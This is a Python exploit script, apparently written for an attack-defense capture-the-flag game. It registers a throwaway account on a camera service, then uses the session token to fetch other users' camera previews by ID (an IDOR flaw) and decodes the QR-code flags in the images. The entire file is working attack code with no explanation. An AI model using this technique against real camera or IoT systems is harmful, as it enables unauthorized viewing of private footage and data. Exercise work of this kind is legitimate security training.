#!/usr/bin/env python3
import secrets
import sys

import requests

from common import PORT, decode_qr, get_attack_data


def attacker_session(base: str) -> str:
    login = "atk" + secrets.token_hex(6)
    password = secrets.token_hex(12)
    response = requests.post(
        f"{base}/api/system/register",
        json={"login": login, "password": password, "displayName": "Attacker"},
        timeout=10,
    )
    response.raise_for_status()
    response = requests.post(
        f"{base}/api/system/auth",
        json={"authType": "password", "login": login, "password": password},
        timeout=10,
    )
    response.raise_for_status()
    return response.json()["token"]


def main():
    if len(sys.argv) < 2:
        print("usage: idor.py <target_host> [camera_id ...]", file=sys.stderr)
        return 2
    target = sys.argv[1]
    base = f"http://{target}:{PORT}"
    if len(sys.argv) > 2:
        camera_ids = sys.argv[2:]
    else:
        camera_ids = [
            entry["camera_id"]
            for entry in get_attack_data(target)
            if entry.get("camera_id") is not None
        ]
    if not camera_ids:
        print("no camera_id values in attack data", file=sys.stderr)
        return 1
    token = attacker_session(base)
    headers = {"Authorization": f"Bearer {token}"}
    for camera_id in camera_ids:
        response = requests.get(
            f"{base}/api/units/{camera_id}/preview", headers=headers, timeout=10
        )
        if response.status_code != 200:
            continue
        flag = decode_qr(response.content)
        if flag:
            print(flag)
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
